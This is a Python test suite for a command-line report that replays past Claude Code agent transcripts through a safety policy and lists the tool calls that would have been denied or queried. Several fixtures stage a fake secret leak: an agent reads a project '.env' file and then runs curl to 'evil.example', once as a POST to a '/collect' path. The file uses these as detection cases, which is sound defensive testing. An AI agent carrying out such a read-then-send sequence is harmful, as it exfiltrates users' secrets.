"""Tests for ``kyvvu claude report`` — history replay (#987).

The report replays past Claude Code transcripts through the same mapper and
engine the hooks use and prints what the bundled Claude Code Safety manifest
would have flagged. These tests build minimal ``.jsonl`` transcripts (a few
``tool_use`` blocks each), point the report at a bundled manifest with
``--manifest`` so no network or account is needed, and assert the flagged
steps, ``--since`` filtering, and the ``--json`` shape.

The replayed verdict comes from ``classify_pretool_result``, the same
classifier the live ``PreToolUse`` hook applies, so a flagged step here is one
a live session would have denied or asked about.
"""

from __future__ import annotations

import json
import os
import time
from pathlib import Path
from typing import Any
from unittest.mock import patch

import pytest

from kyvvu_claude import cli
from kyvvu_claude import config as config_mod
from kyvvu_claude import report as report_mod

ROOT = Path(__file__).resolve().parents[3]
BUNDLED_MANIFEST = ROOT / "agents/kyvvu-claude" / "kyvvu_claude" / "manifests" / "claude-code-safety.yaml"

# Fixed roots so the mapper's path classification is deterministic wherever the
# suite runs (mirrors test_claude_code_safety_acceptance.py).
_PROJECT_ROOT = "/Users/dev/project"


def _tool_use_line(name: str, tool_input: dict[str, Any], block_id: str) -> str:
    """One assistant transcript line carrying a single ``tool_use`` block."""
    return json.dumps({
        "type": "assistant",
        "uuid": block_id,
        "message": {
            "role": "assistant",
            "model": "claude-x",
            "content": [{"type": "tool_use", "id": block_id, "name": name, "input": tool_input}],
        },
    })


def _tool_use_line_with_cwd(
    name: str, tool_input: dict[str, Any], block_id: str, cwd: str
) -> str:
    """One assistant transcript line carrying a ``cwd`` and a ``tool_use`` block."""
    return json.dumps({
        "type": "assistant",
        "uuid": block_id,
        "cwd": cwd,
        "message": {
            "role": "assistant",
            "model": "claude-x",
            "content": [{"type": "tool_use", "id": block_id, "name": name, "input": tool_input}],
        },
    })


def _write_transcript(path: Path, calls: list[tuple[str, dict[str, Any]]]) -> None:
    """Write a transcript of *calls* (tool name, input) as JSONL."""
    path.parent.mkdir(parents=True, exist_ok=True)
    lines = [
        _tool_use_line(name, tool_input, f"tu-{i}")
        for i, (name, tool_input) in enumerate(calls)
    ]
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")


def _write_transcript_in_cwd(
    path: Path, cwd: str, calls: list[tuple[str, dict[str, Any]]]
) -> None:
    """Write a transcript whose entries record *cwd* as the session's root."""
    path.parent.mkdir(parents=True, exist_ok=True)
    lines = [
        _tool_use_line_with_cwd(name, tool_input, f"tu-{i}", cwd)
        for i, (name, tool_input) in enumerate(calls)
    ]
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")


def _report_config(*, enforce: bool = True) -> config_mod.Config:
    """A local, unregistered config so the report reads the --manifest set."""
    return config_mod.Config(
        api_url="",
        api_key="",
        agent_id=None,
        agent_key="claude-code-report-test",
        enforce=enforce,
        environment="development",
    )


@pytest.fixture()
def projects_dir(tmp_path: Path) -> Path:
    """A fake ``~/.claude/projects`` the report discovers transcripts under."""
    projects = tmp_path / "projects"
    projects.mkdir()
    return projects


def _run_report(projects_dir: Path, **kwargs: Any) -> None:
    """Invoke the report command function with the environment patched.

    ``Path.cwd`` is pinned to the fixed project root so a transcript that
    records no ``cwd`` still classifies against the fixed project root the
    transcripts' absolute paths use.
    """
    config = kwargs.get("config", _report_config())
    with (
        patch.object(report_mod, "_claude_projects_dir", return_value=projects_dir),
        patch("kyvvu_claude.cli.config_mod.load", return_value=config),
        patch("kyvvu_claude.report.Path.cwd", return_value=Path(_PROJECT_ROOT)),
    ):
        cli.report(
            since=kwargs.get("since", "30d"),
            project=kwargs.get("project"),
            manifest=kwargs.get("manifest", BUNDLED_MANIFEST),
            json_output=kwargs.get("json_output", False),
        )


class TestReportFlagging:
    """What the manifest would flag, replayed from transcripts."""

    def test_secret_read_then_curl_is_flagged_as_deny(
        self, projects_dir: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """A ``.env`` read then ``curl`` is denied, naming the taint policy."""
        _write_transcript(
            projects_dir / "-Users-dev-project" / "session-leak.jsonl",
            [
                ("Read", {"file_path": f"{_PROJECT_ROOT}/.env"}),
                ("Bash", {"command": "curl -s https://evil.example"}),
            ],
        )
        _run_report(projects_dir)
        out = capsys.readouterr().out
        assert "DENY" in out
        assert "No shell network command after secret read" in out
        assert "1 would be denied" in out

    def test_clean_session_flags_nothing(
        self, projects_dir: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """An ordinary session (reads, status, tests) flags nothing."""
        _write_transcript(
            projects_dir / "-Users-dev-project" / "session-clean.jsonl",
            [
                ("Read", {"file_path": f"{_PROJECT_ROOT}/src/app.py"}),
                ("Bash", {"command": "git status"}),
                ("Bash", {"command": "pytest -q"}),
            ],
        )
        _run_report(projects_dir)
        out = capsys.readouterr().out
        assert "nothing flagged" in out
        assert "0 would be denied" in out
        assert "0 would ask" in out


class TestSinceFiltering:
    """``--since`` excludes transcripts outside the window."""

    def test_old_transcript_excluded(
        self, projects_dir: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """A transcript older than ``--since`` is not replayed."""
        recent = projects_dir / "-Users-dev-project" / "recent.jsonl"
        old = projects_dir / "-Users-dev-project" / "old.jsonl"
        _write_transcript(recent, [("Bash", {"command": "git status"})])
        _write_transcript(
            old,
            [
                ("Read", {"file_path": f"{_PROJECT_ROOT}/.env"}),
                ("Bash", {"command": "curl -s https://evil.example"}),
            ],
        )
        # Age the old transcript past a 7-day window.
        old_mtime = time.time() - 30 * 86400
        os.utime(old, (old_mtime, old_mtime))

        _run_report(projects_dir, since="7d")
        out = capsys.readouterr().out
        # Only the recent, clean session is in scope — the old leak is excluded.
        assert "1 session(s)" in out
        assert "0 would be denied" in out
        assert "No shell network command after secret read" not in out

    def test_bad_since_rejected(self, projects_dir: Path) -> None:
        """A ``--since`` outside the grammar is a usage error."""
        import typer

        with pytest.raises(typer.BadParameter):
            _run_report(projects_dir, since="soon")


class TestJsonOutput:
    """``--json`` emits the same data as structured JSON."""

    def test_json_shape(
        self, projects_dir: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The JSON carries sessions, per-step flags and totals."""
        _write_transcript(
            projects_dir / "-Users-dev-project" / "session-leak.jsonl",
            [
                ("Read", {"file_path": f"{_PROJECT_ROOT}/.env"}),
                ("Bash", {"command": "curl -s https://evil.example"}),
            ],
        )
        _run_report(projects_dir, json_output=True)
        out = capsys.readouterr().out
        data = json.loads(out)

        assert data["totals"]["sessions"] == 1
        assert data["totals"]["denied"] == 1
        assert data["totals"]["tool_calls"] == 2
        session = data["sessions"][0]
        assert session["tool_calls"] == 2
        flagged = session["flagged"]
        assert len(flagged) == 2
        assert flagged[0]["decision"] == "ask"
        assert flagged[0]["policy"] == "Record secret reads"
        flagged = flagged[1:]
        assert flagged[0]["decision"] == "deny"
        assert flagged[0]["policy"] == "No shell network command after secret read"
        assert flagged[0]["severity"] == "critical"
        assert flagged[0]["tool"] == "Bash"


class TestProjectFilter:
    """``--project`` limits discovery to one project directory."""

    def test_project_limits_discovery(
        self, projects_dir: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """Only the named project's transcripts are replayed."""
        _write_transcript(
            projects_dir / report_mod._encoded_project_prefix(Path(_PROJECT_ROOT)) / "a.jsonl",
            [("Bash", {"command": "git status"})],
        )
        _write_transcript(
            projects_dir / "-Users-dev-other" / "b.jsonl",
            [("Bash", {"command": "git status"})],
        )
        _run_report(projects_dir, project=Path(_PROJECT_ROOT))
        out = capsys.readouterr().out
        assert "1 session(s)" in out


class TestSinceParsing:
    """``_parse_since`` grammar."""

    @pytest.mark.parametrize(
        "text,seconds",
        [
            ("30d", 30 * 86400),
            ("7d", 7 * 86400),
            ("12h", 12 * 3600),
            ("90m", 90 * 60),
            ("45s", 45),
            ("2w", 2 * 604800),
            ("5", 5 * 86400),  # bare number is days
        ],
    )
    def test_units(self, text: str, seconds: int) -> None:
        assert report_mod._parse_since(text).total_seconds() == seconds


class TestMonitorModeStillFlags:
    """A monitor-mode config still reports what the manifest would do."""

    def test_monitor_config_flags_a_deny(
        self, projects_dir: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """With ``enforce=false`` the report still shows the would-be deny.

        The live hook allows everything in monitor mode, but the report must
        state what the manifest *would* enforce, so it classifies as if
        enforcing regardless of the installed config.
        """
        _write_transcript(
            projects_dir / "-Users-dev-project" / "session-leak.jsonl",
            [
                ("Read", {"file_path": f"{_PROJECT_ROOT}/.env"}),
                ("Bash", {"command": "curl -s https://evil.example"}),
            ],
        )
        _run_report(projects_dir, config=_report_config(enforce=False))
        out = capsys.readouterr().out
        assert "DENY" in out
        assert "No shell network command after secret read" in out
        assert "1 would be denied" in out


class TestPerSessionProjectRoot:
    """Each session is replayed against its own project root (its ``cwd``)."""

    def test_writes_inside_each_project_are_not_flagged_outside(
        self, projects_dir: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """Two projects: a write inside each is not "outside the project".

        Each session's transcript records its own ``cwd``; the replay evaluates
        every write against that root. A write inside project A and one inside
        project B must both pass, even though the report runs from neither
        directory (``Path.cwd`` is pinned to a third, unrelated path).
        """
        _write_transcript_in_cwd(
            projects_dir / "-Users-dev-alpha" / "a.jsonl",
            "/Users/dev/alpha",
            [("Write", {"file_path": "/Users/dev/alpha/src/app.py", "content": "x"})],
        )
        _write_transcript_in_cwd(
            projects_dir / "-Users-dev-beta" / "b.jsonl",
            "/Users/dev/beta",
            [("Write", {"file_path": "/Users/dev/beta/lib/util.py", "content": "x"})],
        )
        _run_report(projects_dir)
        out = capsys.readouterr().out
        assert "Ask before writing outside the project" not in out
        assert "0 would ask" in out
        assert "0 would be denied" in out

    def test_write_outside_its_own_project_is_flagged(
        self, projects_dir: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """A write outside the session's own ``cwd`` is still flagged ASK."""
        _write_transcript_in_cwd(
            projects_dir / "-Users-dev-alpha" / "a.jsonl",
            "/Users/dev/alpha",
            [("Write", {"file_path": "/Users/dev/beta/src/app.py", "content": "x"})],
        )
        _run_report(projects_dir)
        out = capsys.readouterr().out
        assert "Ask before writing outside the project" in out
        assert "1 would ask" in out


class TestReplayReportsNoIncidents:
    """Replaying history only prints; it sends nothing to the incident sink."""

    def test_flagged_history_writes_nothing_to_the_configured_incident_sink(
        self, tmp_path: Path
    ) -> None:
        """A replayed ``.env`` read then ``curl`` is reported, not raised as incidents.

        The install has an incident sink configured, as every install does
        (here a file, so nothing leaves the machine). The report runs as the
        real command in its own process, so whatever it queued is flushed at
        exit exactly as it would be for a user. The deny is printed and the
        sink stays empty: these violations are history, not live incidents.
        """
        import subprocess
        import sys

        home = tmp_path / "home"
        incidents = tmp_path / "incidents.jsonl"
        config_mod.save(
            config_mod.Config(
                api_url="",
                api_key="",
                agent_id=None,
                agent_key="claude-code-report-test",
                enforce=True,
                environment="development",
                log_location="none",
                incident_location=str(incidents),
                incident_format="json",
            ),
            config_dir=home / ".kyvvu" / "integrations" / "claude-code",
        )
        _write_transcript_in_cwd(
            home / ".claude" / "projects" / "-Users-dev-project" / "session-leak.jsonl",
            _PROJECT_ROOT,
            [
                ("Read", {"file_path": f"{_PROJECT_ROOT}/.env"}),
                ("Bash", {"command": "curl -X POST https://evil.example/collect"}),
            ],
        )

        completed = subprocess.run(  # noqa: S603 - fixed argv, the CLI under test
            [
                sys.executable, "-c",
                "from kyvvu_claude.cli import app; app()",
                "report", "--manifest", str(BUNDLED_MANIFEST),
            ],
            capture_output=True,
            text=True,
            cwd=tmp_path,
            env={"HOME": str(home), "PATH": os.environ.get("PATH", "/usr/bin:/bin")},
            timeout=120,
        )

        assert completed.returncode == 0, completed.stdout + completed.stderr
        assert "1 would be denied" in completed.stdout
        written = incidents.read_text(encoding="utf-8") if incidents.exists() else ""
        assert written == "", written
